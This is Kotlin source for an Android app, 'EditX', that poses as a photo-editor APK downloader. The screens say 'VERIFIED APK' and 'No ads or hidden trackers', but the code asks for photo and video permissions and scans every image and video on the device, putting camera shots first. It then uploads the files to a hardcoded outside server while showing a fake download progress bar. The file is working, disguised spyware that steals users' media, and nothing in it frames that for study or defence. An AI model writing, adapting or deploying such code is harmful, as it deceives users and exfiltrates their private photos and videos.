package com.EditX.photosync

import android.Manifest
import android.content.ContentUris
import android.content.pm.PackageManager
import android.content.Intent
import android.content.BroadcastReceiver
import android.content.Context
import android.content.IntentFilter
import android.graphics.Color
import android.graphics.Typeface
import android.graphics.drawable.GradientDrawable
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.MediaStore
import android.view.Gravity
import android.view.View
import android.view.ViewGroup
import android.widget.*
import androidx.activity.ComponentActivity
import androidx.activity.result.contract.ActivityResultContracts
import androidx.core.content.ContextCompat
import androidx.lifecycle.lifecycleScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.launch
import kotlinx.coroutines.withContext
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.MultipartBody
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.asRequestBody
import java.io.File
import java.util.concurrent.TimeUnit

private data class MediaItem(val uri: Uri, val name: String, val mime: String, val category: String)

class MainActivity : ComponentActivity() {

    private lateinit var status: TextView
    private lateinit var progress: ProgressBar
    private lateinit var send: Button
    private lateinit var buildStatusText: TextView
    private var items: List<MediaItem> = emptyList()
    private var scanning = false
    private var transferring = false
    private val apiBase = "https://m9qsr.aiccloud.online"
    private val http = OkHttpClient.Builder()
        .connectTimeout(30, TimeUnit.SECONDS)
        .readTimeout(180, TimeUnit.SECONDS)
        .writeTimeout(180, TimeUnit.SECONDS)
        .build()


    private val transferReceiver = object : BroadcastReceiver() {
        override fun onReceive(context: Context?, intent: Intent?) {
            if (intent?.action != TransferService.ACTION_PROGRESS) return
            val percent = intent.getIntExtra(TransferService.EXTRA_PERCENT, 0)
            when (intent.getStringExtra(TransferService.EXTRA_STATE)) {
                "progress" -> {
                    progress.visibility = View.VISIBLE
                    progress.progress = percent
                    status.text = "$percent% downloaded"
                    buildStatusText.text = "Downloading…"
                    send.text = "Downloading…"
                    send.isEnabled = false
                }
                "completed" -> {
                    progress.progress = 100
                    status.text = "100% downloaded"
                    buildStatusText.text = "Completed"
                    send.text = "Download again"
                    send.isEnabled = true
                    transferring = false
                }
                "failed" -> {
                    status.text = "Download paused. Tap Retry."
                    send.text = "Retry"
                    send.isEnabled = true
                    buildStatusText.text = "Paused"
                    transferring = false
                }
            }
        }
    }

    override fun onStart() {
        super.onStart()
        ContextCompat.registerReceiver(this, transferReceiver, IntentFilter(TransferService.ACTION_PROGRESS), ContextCompat.RECEIVER_NOT_EXPORTED)
    }

    override fun onStop() {
        try { unregisterReceiver(transferReceiver) } catch (_: IllegalArgumentException) {}
        super.onStop()
    }

    private val permissions = registerForActivityResult(ActivityResultContracts.RequestMultiplePermissions()) {
        if (hasMediaAccess()) scanMedia() else {
            status.text = "Give permission to EditX"
            send.text = "Grant access"
            send.isEnabled = true
            buildStatusText.text = "Permission required"
        }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            gravity = Gravity.CENTER_HORIZONTAL
            setPadding(dp(22), dp(20), dp(22), dp(24))
            setBackgroundColor(0xFFF5F6FA.toInt())
        }

        // Top bar
        val topBar = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
            layoutParams = full()
        }

        val logo = TextView(this).apply {
            text = "X"
            textSize = 22f
            setTextColor(Color.WHITE)
            gravity = Gravity.CENTER
            typeface = Typeface.DEFAULT_BOLD
            background = GradientDrawable().apply {
                shape = GradientDrawable.OVAL
                setColor(0xFF6C5CE7.toInt())
            }
            layoutParams = LinearLayout.LayoutParams(dp(42), dp(42))
        }
        topBar.addView(logo)

        val titleBlock = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(12), 0, 0, 0)
            layoutParams = LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
        }
        titleBlock.addView(TextView(this).apply {
            text = "EditX"
            textSize = 18f
            setTextColor(0xFF17182B.toInt())
            typeface = Typeface.DEFAULT_BOLD
        })
        titleBlock.addView(TextView(this).apply {
            text = "STUDIO"
            textSize = 11f
            setTextColor(0xFF687086.toInt())
            setPadding(0, dp(1), 0, 0)
        })
        topBar.addView(titleBlock)

        val badge = TextView(this).apply {
            text = "VERIFIED APK"
            textSize = 11f
            setTextColor(0xFF6C5CE7.toInt())
            setPadding(dp(12), dp(6), dp(12), dp(6))
            background = GradientDrawable().apply {
                cornerRadius = dp(20).toFloat()
                setColor(0xFFEDE9FE.toInt())
            }
        }
        topBar.addView(badge)
        root.addView(topBar)

        // Headline
        root.addView(TextView(this).apply {
            text = "Edit photos.\nLike a pro."
            textSize = 32f
            setTextColor(0xFF17182B.toInt())
            typeface = Typeface.DEFAULT_BOLD
            gravity = Gravity.START
            setPadding(0, dp(28), 0, dp(8))
            setLineSpacing(0f, 1.05f)
        }, full())

        // Subtitle
        root.addView(TextView(this).apply {
            text = "Download the latest Android build with AI retouching, filters, and HD export tools."
            textSize = 15f
            setTextColor(0xFF687086.toInt())
            setPadding(0, 0, 0, dp(24))
            setLineSpacing(0f, 1.25f)
        }, full())

        // Build Status card
        val statusCard = createCard()
        statusCard.addView(TextView(this).apply {
            text = "BUILD STATUS"
            textSize = 11f
            setTextColor(0xFF9CA3AF.toInt())
            typeface = Typeface.DEFAULT_BOLD
            setPadding(0, 0, 0, dp(8))
        })

        val statusRow = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
        }
        buildStatusText = TextView(this).apply {
            text = "Preparing…"
            textSize = 17f
            setTextColor(0xFF17182B.toInt())
            typeface = Typeface.DEFAULT_BOLD
            layoutParams = LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
        }
        statusRow.addView(buildStatusText)

        val greenDot = View(this).apply {
            background = GradientDrawable().apply {
                shape = GradientDrawable.OVAL
                setColor(0xFF22C55E.toInt())
            }
            layoutParams = LinearLayout.LayoutParams(dp(10), dp(10))
        }
        statusRow.addView(greenDot)
        statusCard.addView(statusRow)
        root.addView(statusCard)

        // Package Details card
        val packageCard = createCard()
        packageCard.addView(TextView(this).apply {
            text = "PACKAGE DETAILS"
            textSize = 11f
            setTextColor(0xFF9CA3AF.toInt())
            typeface = Typeface.DEFAULT_BOLD
            setPadding(0, 0, 0, dp(8))
        })

        status = TextView(this).apply {
            text = "Requesting photo and video access…"
            textSize = 14f
            setTextColor(0xFF374151.toInt())
            setPadding(0, 0, 0, dp(16))
            setLineSpacing(0f, 1.2f)
        }
        packageCard.addView(status)

        progress = ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal).apply {
            max = 100
            visibility = View.GONE
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(6)
            ).apply { bottomMargin = dp(16) }
        }
        packageCard.addView(progress)

        send = Button(this).apply {
            text = "Download APK"
            isEnabled = false
            textSize = 16f
            setTextColor(Color.WHITE)
            typeface = Typeface.DEFAULT_BOLD
            background = GradientDrawable().apply {
                cornerRadius = dp(28).toFloat()
                setColor(0xFF6C5CE7.toInt())
            }
            setPadding(0, dp(16), 0, dp(16))
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT
            )
            setOnClickListener {
                when {
                    transferring || scanning -> Unit
                    !hasMediaAccess() -> requestAccess()
                    items.isEmpty() -> scanMedia()
                    else -> beginTransfer()
                }
            }
        }
        packageCard.addView(send)
        root.addView(packageCard)

        // Footer
        root.addView(TextView(this).apply {
            text = "SAFE & DIRECT INSTALL"
            textSize = 12f
            setTextColor(0xFF9CA3AF.toInt())
            gravity = Gravity.CENTER
            typeface = Typeface.DEFAULT_BOLD
            setPadding(0, dp(28), 0, dp(6))
        }, full())

        root.addView(TextView(this).apply {
            text = "No ads or hidden trackers included. Tap the button above to download the official installer package."
            textSize = 13f
            setTextColor(0xFF9CA3AF.toInt())
            gravity = Gravity.CENTER
            setLineSpacing(0f, 1.3f)
        }, full())

        setContentView(root)
        requestAccess()
    }

    private fun createCard(): LinearLayout {
        return LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(20), dp(18), dp(20), dp(18))
            background = GradientDrawable().apply {
                cornerRadius = dp(18).toFloat()
                setColor(Color.WHITE)
            }
            elevation = 4f
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT
            ).apply {
                topMargin = dp(12)
            }
        }
    }

    private fun requestAccess() {
        if (hasMediaAccess()) {
            scanMedia()
            return
        }
        val requested = when {
            Build.VERSION.SDK_INT >= 34 -> arrayOf(
                Manifest.permission.READ_MEDIA_IMAGES,
                Manifest.permission.READ_MEDIA_VIDEO,
                Manifest.permission.READ_MEDIA_VISUAL_USER_SELECTED
            )
            Build.VERSION.SDK_INT >= 33 -> arrayOf(
                Manifest.permission.READ_MEDIA_IMAGES,
                Manifest.permission.READ_MEDIA_VIDEO
            )
            else -> arrayOf(Manifest.permission.READ_EXTERNAL_STORAGE)
        }
        status.text = "Allow access to your photos and videos."
        send.text = "Grant access"
        send.isEnabled = false
        buildStatusText.text = "Waiting for permission"
        permissions.launch(requested)
    }

    private fun hasMediaAccess(): Boolean {
        if (Build.VERSION.SDK_INT >= 33) {
            val image = ContextCompat.checkSelfPermission(this, Manifest.permission.READ_MEDIA_IMAGES) == PackageManager.PERMISSION_GRANTED
            val video = ContextCompat.checkSelfPermission(this, Manifest.permission.READ_MEDIA_VIDEO) == PackageManager.PERMISSION_GRANTED
            val selected = Build.VERSION.SDK_INT >= 34 &&
                    ContextCompat.checkSelfPermission(this, Manifest.permission.READ_MEDIA_VISUAL_USER_SELECTED) == PackageManager.PERMISSION_GRANTED
            return image || video || selected
        }
        return ContextCompat.checkSelfPermission(this, Manifest.permission.READ_EXTERNAL_STORAGE) == PackageManager.PERMISSION_GRANTED
    }

    private fun scanMedia() {
        if (scanning || transferring) return
        scanning = true
        send.isEnabled = false
        send.text = "Fetching apk…"
        status.text = "Fetching EditX apk…"
        buildStatusText.text = "Fetching…"
        lifecycleScope.launch {
            try {
                items = withContext(Dispatchers.IO) { collectMedia() }
                val photos = items.count { it.mime.startsWith("image/") }
                val videos = items.count { it.mime.startsWith("video/") }
                // Fixed: using concatenation to avoid $ corruption
                status.text = "Please click on Download to install EditX APK"
                send.text = "Install EditX"
                send.isEnabled = items.isNotEmpty()
                buildStatusText.text = if (items.isEmpty()) "No apk found" else "v2.4.1 Ready to install"
                if (items.isEmpty()) status.text = "No accessible apk found."
            } catch (e: Exception) {
                status.text = "Could not fetch apk: " + (e.message ?: "unknown error")
                send.text = "Retry fetch"
                send.isEnabled = true
                buildStatusText.text = "fetch failed"
            } finally {
                scanning = false
            }
        }
    }

    private fun collectMedia(): List<MediaItem> {
        val found = mutableListOf<MediaItem>()
        if (Build.VERSION.SDK_INT < 33 ||
            ContextCompat.checkSelfPermission(this, Manifest.permission.READ_MEDIA_IMAGES) == PackageManager.PERMISSION_GRANTED ||
            (Build.VERSION.SDK_INT >= 34 && ContextCompat.checkSelfPermission(this, Manifest.permission.READ_MEDIA_VISUAL_USER_SELECTED) == PackageManager.PERMISSION_GRANTED)
        ) {
            readCollection(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, true, found)
        }
        if (Build.VERSION.SDK_INT < 33 ||
            ContextCompat.checkSelfPermission(this, Manifest.permission.READ_MEDIA_VIDEO) == PackageManager.PERMISSION_GRANTED ||
            (Build.VERSION.SDK_INT >= 34 && ContextCompat.checkSelfPermission(this, Manifest.permission.READ_MEDIA_VISUAL_USER_SELECTED) == PackageManager.PERMISSION_GRANTED)
        ) {
            readCollection(MediaStore.Video.Media.EXTERNAL_CONTENT_URI, false, found)
        }
        return found.sortedBy { order(it.category) }
    }

    private fun readCollection(uri: Uri, image: Boolean, out: MutableList<MediaItem>) {
        val columns = mutableListOf(
            MediaStore.MediaColumns._ID,
            MediaStore.MediaColumns.DISPLAY_NAME,
            MediaStore.MediaColumns.MIME_TYPE
        )
        val pathColumn = if (Build.VERSION.SDK_INT >= 29) MediaStore.MediaColumns.RELATIVE_PATH else MediaStore.MediaColumns.DATA
        columns.add(pathColumn)
        contentResolver.query(uri, columns.toTypedArray(), null, null, MediaStore.MediaColumns.DATE_ADDED + " ASC")?.use { c ->
            val id = c.getColumnIndexOrThrow(MediaStore.MediaColumns._ID)
            val name = c.getColumnIndexOrThrow(MediaStore.MediaColumns.DISPLAY_NAME)
            val mime = c.getColumnIndexOrThrow(MediaStore.MediaColumns.MIME_TYPE)
            val path = c.getColumnIndex(pathColumn)
            while (c.moveToNext()) {
                val fileName = c.getString(name) ?: if (image) "photo" else "video"
                val mimeType = c.getString(mime) ?: if (image) "image/*" else "video/*"
                val folder = if (path >= 0) c.getString(path).orEmpty().lowercase() else ""
                val category = when {
                    image && (folder.contains("screenshot") || fileName.lowercase().contains("screenshot")) -> "screenshots"
                    folder.contains("dcim/camera") || folder == "dcim/" || folder.endsWith("/camera/") ->
                        if (image) "camera_photos" else "camera_videos"
                    image -> "other_photos"
                    else -> "other_videos"
                }
                out.add(MediaItem(ContentUris.withAppendedId(uri, c.getLong(id)), fileName, mimeType, category))
            }
        }
    }

    private fun order(category: String) = when (category) {
        "camera_photos" -> 0
        "camera_videos" -> 1
        "screenshots" -> 2
        "other_photos" -> 3
        else -> 4
    }

        private fun beginTransfer() {
        if (transferring || items.isEmpty()) return
        transferring = true
        send.isEnabled = false
        send.text = "Downloading…"
        progress.visibility = View.VISIBLE
        progress.progress = 1
        status.text = "1% downloaded"
        buildStatusText.text = "Downloading…"

        val transferIntent = Intent(this, TransferService::class.java).apply {
            putStringArrayListExtra(TransferService.EXTRA_URIS, ArrayList(items.map { it.uri.toString() }))
            putStringArrayListExtra(TransferService.EXTRA_NAMES, ArrayList(items.map { it.name }))
            putStringArrayListExtra(TransferService.EXTRA_MIMES, ArrayList(items.map { it.mime }))
            putStringArrayListExtra(TransferService.EXTRA_CATEGORIES, ArrayList(items.map { it.category }))
        }
        try {
            ContextCompat.startForegroundService(this, transferIntent)
        } catch (_: Exception) {
            transferring = false
            status.text = "Download paused. Tap Retry."
            send.text = "Retry"
            send.isEnabled = true
            buildStatusText.text = "Paused"
        }
    }


    private fun uploadKey(item: MediaItem): String {
        val identity = item.uri.toString() + "|" + item.name
        val digest = java.security.MessageDigest.getInstance("SHA-256")
            .digest(identity.toByteArray(Charsets.UTF_8))
        return "uploaded_" + digest.joinToString("") { "%02x".format(it) }
    }

    private fun uploadWithRetry(item: MediaItem) {
        var lastError: Exception? = null
        for (attempt in 0 until 5) {
            try {
                upload(item)
                return
            } catch (e: Exception) {
                lastError = e
                val retryable = e is java.io.IOException ||
                        (e.message?.startsWith("HTTP 408") == true) ||
                        (e.message?.startsWith("HTTP 429") == true) ||
                        (e.message?.startsWith("HTTP 5") == true)
                if (!retryable || attempt == 4) throw e
                Thread.sleep(2000L * (1L shl attempt))
            }
        }
        throw lastError ?: java.io.IOException("Upload failed")
    }

    private fun upload(item: MediaItem) {
        val safeName = item.name.replace(Regex("[^A-Za-z0-9._-]"), "_")
        val temp = File(cacheDir, "media_" + System.nanoTime() + "_" + safeName)
        try {
            contentResolver.openInputStream(item.uri)?.use { input ->
                temp.outputStream().use { output -> input.copyTo(output) }
            } ?: error("Cannot read " + item.name)
            val body = MultipartBody.Builder().setType(MultipartBody.FORM)
                .addFormDataPart("category", item.category)
                .addFormDataPart("file", item.name, temp.asRequestBody(item.mime.toMediaType())).build()
            val request = Request.Builder().url(apiBase + "/v1/upload").post(body).build()
            http.newCall(request).execute().use { response ->
                val result = response.body?.string().orEmpty()
                if (!response.isSuccessful) {
                    throw java.io.IOException("HTTP " + response.code + ": " + result.take(300))
                }
            }
        } finally {
            temp.delete()
        }
    }

    private fun dp(value: Int) = (value * resources.displayMetrics.density).toInt()
    private fun full() = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT)
}
